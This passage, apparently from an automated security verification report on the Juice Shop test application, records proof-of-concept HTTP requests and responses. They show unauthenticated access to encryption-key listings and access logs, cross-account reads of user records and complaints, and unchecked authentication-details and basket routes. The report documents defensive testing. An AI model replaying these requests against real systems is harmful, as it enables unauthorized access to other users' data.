| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-1336 · injection | clear | 2026-12-27 23:19 CET | [F-042](../assessment/appsec-assessment-juice-shop-standard.html#t-042) |

Runtime test: no result. No proof: the test ran, but no syntax break raised a database error.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 11 | `POST /profile` | account-1 | 302, 30 bytes |
| 12 | `GET /profile` | account-1 | 200, 5128 bytes |
| 13 | `POST /profile` | account-1 | 302, 30 bytes |
| 14 | `GET /profile` | account-1 | 200, 5126 bytes |
| 15 | `POST /profile` | account-1 | 302, 30 bytes |
| 16 | `GET /profile` | account-1 | 200, 5128 bytes |
| 17 | `POST /profile` | account-1 | 302, 30 bytes |
| 18 | `GET /profile` | account-1 | 200, 5126 bytes |
| 19 | `POST /profile` | account-1 | 302, 30 bytes |
| 20 | `GET /profile` | account-1 | 200, 5131 bytes |
| 21 | `POST /profile` | account-1 | 302, 30 bytes |
| 22 | `GET /profile` | account-1 | 200, 5129 bytes |
| 23 | `POST /profile` | account-1 | 302, 30 bytes |
| 24 | `GET /profile` | account-1 | 500, 1044 bytes |
| 25 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 17 more in the HAR file | | |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 32 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — no syntax break raised a database error.
- **Runtime test** — no result. No proof: the test ran, but no syntax break raised a database error.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  crafted 302 · 200 · 500

the agent said: "The Verifier's control-character probe on this input, run before the declared experiment (VER-054)"

experiment check: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof  (plain: no syntax break raised a database error)
```

</details>

Cross-run key `routes/userprofile.ts|CWE-1336` · files: `evidence/T-042-poc.har`, `evidence/T-042-input-compiled-as-template-source-http-1.png` · [test details](#details-t-042)

### Access control

<a id="t-048"></a>
#### 🟥 T-048 · Unauthenticated directory listing of keys and access logs — server.ts:300

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-548 · access control | clear | 2026-12-27 23:23 CET | [F-048](../assessment/appsec-assessment-juice-shop-standard.html#t-048) |

**What the test showed:** Directory listing, because without a login, GET /encryptionkeys returns the same answer as for account-1.

- ✓ **Access shown:** without login got the answer of step 2, identical as compared in code (step 3).
- ✓ **Control:** random path next to it, without login: 200 (step 4), so the target does not answer every path alike.
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-048; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** The access comparison and its expected restriction are recorded separately.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /encryptionkeys` | account-1 | 200, 7955 bytes |
| **3** | `GET /encryptionkeys` | anonymous | 200, 7955 bytes |
| **4** | `GET /vrf9de173b252903c4d` | anonymous | 200, 9984 bytes |

##### Exploit in the application

![Application screenshot evidence/T-048-cde1f0a4dcc642b3-unauthenticated-directory-listing-of-keys-and-access-logs.png](evidence/T-048-cde1f0a4dcc642b3-unauthenticated-directory-listing-of-keys-and-access-logs.png)

```text
Rendered from a recorded response; scripts and external resources disabled. Illustrates recorded step 3. View as anonymous.
```


##### Evidence images

![Evidence image evidence/T-048-cde1f0a4dcc642b3-unauthenticated-directory-listing-of-keys-and-access-logs-http-1.png](evidence/T-048-cde1f0a4dcc642b3-unauthenticated-directory-listing-of-keys-and-access-logs-http-1.png)

![Evidence image evidence/T-048-cde1f0a4dcc642b3-unauthenticated-directory-listing-of-keys-and-access-logs-http-2.png](evidence/T-048-cde1f0a4dcc642b3-unauthenticated-directory-listing-of-keys-and-access-logs-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-048-cde1f0a4dcc642b3-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An anonymous request to /encryptionkeys returns a full 200 directory listing page identical in size to the authenticated account's response, proving the listing requires no login; a random unrelated path returns a different response, ruling out a generic catch-all.
```

**Normal request · step 2** · `GET /encryptionkeys` as account-1 → 200, 7955 bytes

```text
Test agent: Authenticated account requests /encryptionkeys and gets a 200 listing page (body withheld in record).
```

```http
GET /encryptionkeys HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 3** · `GET /encryptionkeys` as anonymous → 200, 7955 bytes

```text
Test agent: Unauthenticated request to the same /encryptionkeys returns an identical 200 directory listing page.
```

```http
GET /encryptionkeys HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<!DOCTYPE html>
<html>
  <head>
    <meta charset='utf-8'> 
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no" />
    <title>listing directory /encryptionkeys</title>
```

**Control · step 4** · `GET /vrf9de173b252903c4d` as anonymous → 200, 9984 bytes

```text
Test agent: Unauthenticated request to an unrelated random path returns a different-length response (control; body withheld in reco…
```

```http
GET /vrf9de173b252903c4d HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/encryptionkeys` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses.
- **Result** — Without a login the same answer as account-1, compared in code; a random path next to it: 200.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /encryptionkeys
Responses  crafted 200, 7955 B · 200, 9984 B

the agent said: "The /encryptionkeys directory listing is reachable without authentication, same as with an account, proving no auth middleware guards it."
```

</details>

Cross-run key `server.ts|CWE-548` · files: `evidence/T-048-cde1f0a4dcc642b3-exchanges.json`, `evidence/T-048-cde1f0a4dcc642b3-poc.har`, `evidence/T-048-cde1f0a4dcc642b3-unauthenticated-directory-listing-of-keys-and-access-logs…`, `evidence/T-048-cde1f0a4dcc642b3-unauthenticated-directory-listing-of-keys-and-access-logs…`, `evidence/T-048-cde1f0a4dcc642b3-unauthenticated-directory-listing-of-keys-and-access-logs…` · [test details](#details-t-048)

<a id="t-072"></a>
#### 🟥 T-072 · Server log files are served without authentication or role check — server.ts:306

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-862 · access control | clear | 2026-12-27 23:26 CET | [F-072](../assessment/appsec-assessment-juice-shop-standard.html#t-072) |

**What the test showed:** Missing authorization, because without a login, GET /support/logs/access.log.2026-12-27 returns the same answer as for account-1.

- ✓ **Access shown:** without login got the answer of step 8, identical as compared in code (step 10).
- ✓ **Control:** random path next to it, without login: 404 (step 11), so the target does not answer every path alike.
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-072; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** The access comparison and its expected restriction are recorded separately.
- **Application screenshot:** none, invalid proof reference, identity or browser.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /support/logs` | anonymous | 200, 8893 bytes |
| **7** | `GET /support/logs/access.log.2026-12-27` | admin-1 | 200, 30196 bytes |
| **8** | `GET /support/logs/access.log.2026-12-27` | account-1 | 200, 30196 bytes |
| **9** | `GET /support/logs/access.log.2026-12-27` | account-2 | 200, 30196 bytes |
| **10** | `GET /support/logs/access.log.2026-12-27` | anonymous | 200, 30196 bytes |
| **11** | `GET /support/logs/vrf293c76085814ac4a` | anonymous | 404, 1054 bytes |

##### Evidence images

![Evidence image evidence/T-072-56043cca772e4af3-server-log-files-are-served-without-authentication-or-role-http-1.png](evidence/T-072-56043cca772e4af3-server-log-files-are-served-without-authentication-or-role-http-1.png)

![Evidence image evidence/T-072-56043cca772e4af3-server-log-files-are-served-without-authentication-or-role-http-2.png](evidence/T-072-56043cca772e4af3-server-log-files-are-served-without-authentication-or-role-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-072-56043cca772e4af3-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 7, whose answer is withheld or not kept; the excerpt of step 8, whose answer is withheld or not kept; the excerpt of step 9, whose answer is withheld or not kept; the excerpt of step 10, whose answer is withheld or not kept; the excerpt of step 11, whose answer is withheld or not kept; mark 1, which is not in the answer shown of step 10.

```text
Test agent's account: An anonymous request to /support/logs/access.log.2026-12-27 returned the full 30196-byte server access log, identical to what admin-1, account-1, and account-2 received, proving no authentication or role check is enforced on this route.
```

**Control · step 7** · `GET /support/logs/access.log.2026-12-27` as admin-1 → 200, 30196 bytes

```text
Test agent: Admin fetches the log file
```

```http
GET /support/logs/access.log.2026-12-27 HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Control · step 8** · `GET /support/logs/access.log.2026-12-27` as account-1 → 200, 30196 bytes

```text
Test agent: Normal account-1 fetches the same log file
```

```http
GET /support/logs/access.log.2026-12-27 HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Control · step 9** · `GET /support/logs/access.log.2026-12-27` as account-2 → 200, 30196 bytes

```text
Test agent: Normal account-2 fetches the same log file
```

```http
GET /support/logs/access.log.2026-12-27 HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 10** · `GET /support/logs/access.log.2026-12-27` as anonymous → 200, 30196 bytes

```text
Test agent: Unauthenticated request fetches the same log file
```

```http
GET /support/logs/access.log.2026-12-27 HTTP/1.1

HTTP/1.1 200 OK

[binary body]
```

**Control · step 11** · `GET /support/logs/vrf293c76085814ac4a` as anonymous → 404, 1054 bytes

```text
Test agent: Unauthenticated request to a nonexistent neighboring path
```

```http
GET /support/logs/vrf293c76085814ac4a HTTP/1.1

HTTP/1.1 404 Not Found

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/support/logs/access.log.2026-12-27` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 6 HTTP responses.
- **Result** — Without a login the same answer as admin-1, compared in code; a random path next to it: 404.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /support/logs/access.log.2026-12-27
Responses  crafted 200, 30196 B · 404, 1054 B

the agent said: "Anonymous requests can fetch server log files without authentication."
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-072-56043cca772e4af3-exchanges.json`, `evidence/T-072-56043cca772e4af3-poc.har`, `evidence/T-072-56043cca772e4af3-server-log-files-are-served-without-authentication-or-rol…`, `evidence/T-072-56043cca772e4af3-server-log-files-are-served-without-authentication-or-rol…` · [test details](#details-t-072)

<a id="t-062"></a>
#### 🟥 T-062 · Any authenticated user can read any user record by ID — server.ts:395

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-639 · access control | clear | 2026-12-28 00:11 CET | [F-062](../assessment/appsec-assessment-juice-shop-standard.html#t-062) |

**What the test showed:** Insecure direct object reference, because account-2 reads the record that account-1 already had.

- ✓ **Access shown:** account-2 got the answer of step 5, identical as compared in code (step 11).
- ✓ **Control:** without login: 401 (step 6), so the resource is not open to everyone.
- ✓ **Rule:** Only the account that owns the record may read or change it. Source: assumed by the Verifier for finding T-062; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** Tested on a record account-1 already had; nothing was created.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /api/Users` | account-1 | 200, 6929 bytes |
| 3 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| 4 | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |
| **5** | `GET /api/Users/2` | account-1 | 200, 315 bytes |
| **6** | `GET /api/Users/2` | anonymous | 401, 972 bytes |
| **7** | `GET /api/Users/3` | account-2 | 200, 300 bytes |
| 8 | `GET /api/Users/3` | account-1 | 200, 300 bytes |
| 10 | `GET /api/Users` | account-2 | 200, 6929 bytes |
| **11** | `GET /api/Users/2` | account-2 | 200, 315 bytes |

##### Evidence images

![Evidence image evidence/T-062-a3933c9d31016b83-any-authenticated-user-can-read-any-user-record-by-id-http-1.png](evidence/T-062-a3933c9d31016b83-any-authenticated-user-can-read-any-user-record-by-id-http-1.png)

![Evidence image evidence/T-062-a3933c9d31016b83-any-authenticated-user-can-read-any-user-record-by-id-http-3.png](evidence/T-062-a3933c9d31016b83-any-authenticated-user-can-read-any-user-record-by-id-http-3.png)

![Evidence image evidence/T-062-a3933c9d31016b83-any-authenticated-user-can-read-any-user-record-by-id-explanation-1.png](evidence/T-062-a3933c9d31016b83-any-authenticated-user-can-read-any-user-record-by-id-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-062-a3933c9d31016b83-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 6, which is not an exact quote from its recorded answer.

```text
Test agent's account: GET /api/Users/:id only checks authentication, not ownership. account-2 requested account-1's record (id=2) and received the full body including account-1's email, identical to what account-1 itself receives; an unauthenticated request to the same id was rejected with 401.
```

**Normal request · step 5** · `GET /api/Users/2` as account-1 → 200, 315 bytes

```text
Test agent: account-1 reads its own record (id=2)
⟦"email":"jim@juice-sh.op"⟧: account-1's own email, as seen by account-1
```

```http
GET /api/Users/2 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":2,"username":"vrfb3b9ae46_plain#",⟦"email":"jim@juice-sh.op"⟧,"role":"customer","deluxeToken":"","lastLoginIp":"","profileImage":"assets/public/images/uploads/default.svg","isActive":true,"createdAt":"2026-12-27T21:14:58.335Z","updatedAt":"2026-12-27T22:18:58.013Z","deletedAt":null}}
```

**Control · step 6** · `GET /api/Users/2` as anonymous → 401, 972 bytes

```text
Test agent: Unauthenticated request to same id is rejected
```

```http
GET /api/Users/2 HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8
```

**Attack · step 11** · `GET /api/Users/2` as account-2 → 200, 315 bytes

```text
Test agent: account-2 requests account-1's record by id and receives it
⟦"email":"jim@juice-sh.op"⟧: same email returned to account-2, proving cross-account read
```

```http
GET /api/Users/2 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":2,"username":"vrfb3b9ae46_plain#",⟦"email":"jim@juice-sh.op"⟧,"role":"customer","deluxeToken":"","lastLoginIp":"","profileImage":"assets/public/images/uploads/default.svg","isActive":true,"createdAt":"2026-12-27T21:14:58.335Z","updatedAt":"2026-12-27T22:18:58.013Z","deletedAt":null}}
```

**Outcome · step 7** · `GET /api/Users/3` as account-2 → 200, 300 bytes

```text
Test agent: account-2's own record differs, proving id=2 belongs to account-1 not account-2
⟦"email":"bender@juice-sh.op"⟧: account-2's own record differs from id=2
```

```http
GET /api/Users/3 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":3,"username":"",⟦"email":"bender@juice-sh.op"⟧,"role":"customer","deluxeToken":"","lastLoginIp":"","profileImage":"assets/public/images/uploads/default.svg","isActive":true,"createdAt":"2026-12-27T21:14:58.335Z","updatedAt":"2026-12-27T21:14:58.335Z","deletedAt":null}}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Users/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 9 HTTP responses.
- **Result** — Another account got the owner's identical answer for a record that names the owner's user name.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Users/:id

the agent said: "A customer token can fetch another user's record by id via GET /api/Users/:id, since the route only checks authentication, not ownership."
verdict not accepted: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /api/Users lists while the other account's GET of it does not hold it; cite both
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-062-a3933c9d31016b83-exchanges.json`, `evidence/T-062-a3933c9d31016b83-poc.har`, `evidence/T-062-a3933c9d31016b83-any-authenticated-user-can-read-any-user-record-by-id-htt…`, `evidence/T-062-a3933c9d31016b83-any-authenticated-user-can-read-any-user-record-by-id-htt…`, `evidence/T-062-a3933c9d31016b83-any-authenticated-user-can-read-any-user-record-by-id-exp…` · [test details](#details-t-062)

<a id="t-081"></a>
#### 🟥 T-081 · Authentication details exposed to any — routes/authenticatedUsers.ts:12

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-862 · access control | clear | 2026-12-28 00:14 CET | [F-081](../assessment/appsec-assessment-juice-shop-standard.html#t-081) |

**What the test showed:** Missing authorization, because account-1 gets the same answer from GET /rest/user/authentication-details as the privileged account admin-1.

- ✓ **Access shown:** account-1 got the answer of step 2, identical as compared in code (step 3).
- ✓ **Control:** without login: 401 (step 5), so the resource is not open to everyone.
- ✓ **Rule:** Only a privileged account may use the function. Source: assumed by the Verifier for finding T-081; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** The access comparison and its expected restriction are recorded separately.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/user/authentication-details` | admin-1 | 200, 8971 bytes |
| **3** | `GET /rest/user/authentication-details` | account-1 | 200, 8971 bytes |
| **4** | `GET /rest/user/authentication-details` | account-2 | 200, 8971 bytes |
| **5** | `GET /rest/user/authentication-details` | anonymous | 401, 972 bytes |
| **6** | `GET /rest/user/vrf4e2a5b468f34047c` | anonymous | 500, 2460 bytes |

##### Evidence images

![Evidence image evidence/T-081-99e7ed60155223ac-authentication-details-exposed-to-any-http-1.png](evidence/T-081-99e7ed60155223ac-authentication-details-exposed-to-any-http-1.png)

![Evidence image evidence/T-081-99e7ed60155223ac-authentication-details-exposed-to-any-http-2.png](evidence/T-081-99e7ed60155223ac-authentication-details-exposed-to-any-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-081-99e7ed60155223ac-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 5, which is not an exact quote from its recorded answer.

```text
Test agent's account: Any authenticated account, not just admins, can call /rest/user/authentication-details and gets the exact same response as an admin would, exposing all users' authentication details to low-privileged customers.
```

**Control · step 2** · `GET /rest/user/authentication-details` as admin-1 → 200, 8971 bytes

```text
Test agent: Admin account requests the authentication-details endpoint and gets 200 with 8971 bytes of data.
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 3** · `GET /rest/user/authentication-details` as account-1 → 200, 8971 bytes

```text
Test agent: Low-privileged account-1 requests the same endpoint and gets an identical 200 response of 8971 bytes, matching the admi…
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 4** · `GET /rest/user/authentication-details` as account-2 → 200, 8971 bytes

```text
Test agent: Low-privileged account-2 also gets the identical 200 response of 8971 bytes.
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Control · step 5** · `GET /rest/user/authentication-details` as anonymous → 401, 972 bytes

```text
Test agent: The same endpoint without any credentials is rejected with 401 Unauthorized, confirming only a login is required, not a…
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8
```

**Control · step 6** · `GET /rest/user/vrf4e2a5b468f34047c` as anonymous → 500, 2460 bytes

```text
Test agent: A random sibling path returns a 500 error, confirming the identical-length match for the real endpoint is not coinciden…
```

```http
GET /rest/user/vrf4e2a5b468f34047c HTTP/1.1

HTTP/1.1 500 Internal Server Error

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/user/authentication-details` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 5 HTTP responses.
- **Result** — A normal account got the same answer as the privileged account.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/user/authentication-details
Responses  crafted 200, 8971 B · 401, 972 B · 500, 2460 B

the agent said: "A low-privileged customer (account-1) bearer token can read /rest/user/authentication-details and see all accounts' emails/roles, same data a privileged account would see; this data should be restricted to privileged use only."
```

</details>

Cross-run key `routes/authenticatedusers.ts|CWE-862` · files: `evidence/T-081-99e7ed60155223ac-exchanges.json`, `evidence/T-081-99e7ed60155223ac-poc.har`, `evidence/T-081-99e7ed60155223ac-authentication-details-exposed-to-any-http-1.png`, `evidence/T-081-99e7ed60155223ac-authentication-details-exposed-to-any-http-2.png` · [test details](#details-t-081)

<a id="t-076"></a>
#### 🟥 T-076 · Any authenticated user can list all complaints — server.ts:411

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-862 · access control | clear | 2026-12-28 00:18 CET | [F-076](../assessment/appsec-assessment-juice-shop-standard.html#t-076) |

**What the test showed:** Missing authorization, because account-2 reads the record that account-1 created.

- ✓ **Access shown:** account-2 got the answer of step 6, identical as compared in code (step 8).
- ✓ **Control:** without login: 401 (step 7), so the resource is not open to everyone.
- ✓ **Rule:** Only the account that owns the record may read or change it. Source: assumed by the Verifier for finding T-076; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** Tested on a resource account-1 created; the record with the marker stays on the target.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **5** | `POST /api/Complaints` | account-1 | 201, 172 bytes |
| **6** | `GET /api/Complaints` | account-1 | 200, 364 bytes |
| **7** | `GET /api/Complaints` | anonymous | 401, 972 bytes |
| **8** | `GET /api/Complaints` | account-2 | 200, 364 bytes |

##### Evidence images

![Evidence image evidence/T-076-any-authenticated-user-can-list-all-complaints-http-1.png](evidence/T-076-any-authenticated-user-can-list-all-complaints-http-1.png)

![Evidence image evidence/T-076-any-authenticated-user-can-list-all-complaints-http-2.png](evidence/T-076-any-authenticated-user-can-list-all-complaints-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-076-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: account-1 created a complaint containing marker vrf7497e5be1b8d5eb4; account-2, a different authenticated user, retrieved that same complaint via GET /api/Complaints, proving no owner scoping. An unauthenticated request is rejected, confirming the leak requires only any valid login, not ownership.
```

**Normal request · step 5** · `POST /api/Complaints` as account-1 → 201, 172 bytes

```text
Test agent: account-1 creates a complaint containing the marker
```

```http
POST /api/Complaints HTTP/1.1

{"message":"vrf7497e5be1b8d5eb4"}

HTTP/1.1 201 Created
location: /api/Complaints/2
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":2,"message":"vrf7497e5be1b8d5eb4","updatedAt":"2026-12-27T23:17:26.397Z","createdAt":"2026-12-27T23:17:26.397Z","UserId":null,"file":null}}
```

**Normal request · step 6** · `GET /api/Complaints` as account-1 → 200, 364 bytes

```text
Test agent: account-1 reads the complaints list and sees its own marker complaint
```

```http
GET /api/Complaints HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"UserId":3,"id":1,"message":"I'll build my own eCommerce business! With Black Jack! And Hookers!","file":null,"createdAt":"2026-12-27T21:14:58.881Z","updatedAt":"2026-12-27T21:14:58.881Z"},{"UserId":null,"id":2,"message":"vrf7497e5be1b8d5eb4","file":null,"createdAt":"2026-12-27T23:17:26.397Z","updatedAt":"2026-12-27T23:17:26.397Z"}]}
```

**Control · step 7** · `GET /api/Complaints` as anonymous → 401, 972 bytes

```text
Test agent: same request without credentials is rejected
```

```http
GET /api/Complaints HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

HTTP/1.1 401 Unauthorized
```

**Outcome · step 8** · `GET /api/Complaints` as account-2 → 200, 364 bytes

```text
Test agent: account-2, a different user, reads the identical list including account-1's marker complaint
⟦"message":"vrf7497e5be1b8d5eb4"⟧: account-1's marker complaint visible to account-2
```

```http
GET /api/Complaints HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"UserId":3,"id":1,"message":"I'll build my own eCommerce business! With Black Jack! And Hookers!","file":null,"createdAt":"2026-12-27T21:14:58.881Z","updatedAt":"2026-12-27T21:14:58.881Z"},{"UserId":null,"id":2,⟦"message":"vrf7497e5be1b8d5eb4"⟧,"file":null,"createdAt":"2026-12-27T23:17:26.397Z","updatedAt":"2026-12-27T23:17:26.397Z"}]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Complaints` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 4 HTTP responses.
- **Result** — account-2 read the record that account-1 created, with its marker; without a login the marker did not show.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Complaints

the agent said: "Any authenticated user can list all complaints via GET /api/Complaints, not just their own; account-1's complaint should not be visible to account-2 if properly scoped, but the finding claims it is visible."
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-076-exchanges.json`, `evidence/T-076-poc.har`, `evidence/T-076-any-authenticated-user-can-list-all-complaints-http-1.png`, `evidence/T-076-any-authenticated-user-can-list-all-complaints-http-2.png` · [test details](#details-t-076)

<a id="t-075"></a>
#### 🟥 T-075 · Missing authorization on product update and basket item routes

**Verified** · confidence medium · 🟠 High, unchanged

**What the test showed:** A request without a login changed a record that account-1 created; account-1's next read showed its marker.

**Limits:** 2 of 2 locations tested. Confirmed at `server.ts:538`. Undecided at `server.ts:400`. Tested on a resource account-1 created and a request without a login wrote to; the record with the markers stays on the target.

[test details](#details-t-075)

##### 🟦 Location server.ts:400 · variant-002

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-862 · access control | not-reviewed | 2026-12-28 00:21 CET | [F-075](../assessment/appsec-assessment-juice-shop-standard.html#t-075) |

Runtime test: no result. Limit reached: the test agent's steps for this finding; raise them with --max-attempts.

- **Saved runtime verdict:** `inconclusive`

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /api/BasketItems` | account-1 | 200, 1300 bytes |
| 3 | `GET /api/BasketItems` | account-2 | 200, 1300 bytes |
| 4 | `GET /api/BasketItems/4` | account-1 | 200, 154 bytes |
| 5 | `GET /api/BasketItems/4` | anonymous | 401, 972 bytes |
| 6 | `GET /rest/basket/1` | account-1 | 200, 1994 bytes |
| 7 | `GET /api/BasketItems/1` | account-1 | 200, 154 bytes |
| 8 | `GET /rest/basket/2` | account-2 | 200, 2015 bytes |
| 9 | `GET /api/BasketItems/4` | account-2 | 200, 154 bytes |
| 11 | `GET /api/BasketItems/1` | anonymous | 401, 972 bytes |
| 12 | `GET /api/BasketItems/1` | account-2 | 200, 154 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/BasketItems/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 10 HTTP responses.
- **Result** — The recorded evidence did not pass the proof check.
- **Runtime test** — no result. Limit reached: the test agent's steps for this finding; raise them with --max-attempts.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/BasketItems/:id

the agent said: "A normal user's JWT can read another user's basket item via GET /api/BasketItems/:id, since the handler does not check basket ownership."
verdict not accepted: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /api/BasketItems lists while the other account's GET of it does not hold it; cite both
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-075-3cc41b683029686d-poc.har`, `evidence/T-075-3cc41b683029686d-missing-authorization-on-product-update-and-basket-item-h…`

##### 🟥 Location server.ts:538 · variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-862 · access control | clear | 2026-12-28 01:03 CET | [F-075](../assessment/appsec-assessment-juice-shop-standard.html#t-075) |

**What the test showed:** Missing authorization, because a request without login changed the record that account-1 created.

- ✓ **Access shown:** without login got the answer (step 4).
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-075; no rule was declared for the request.

Confirmed: the access violates the rule.

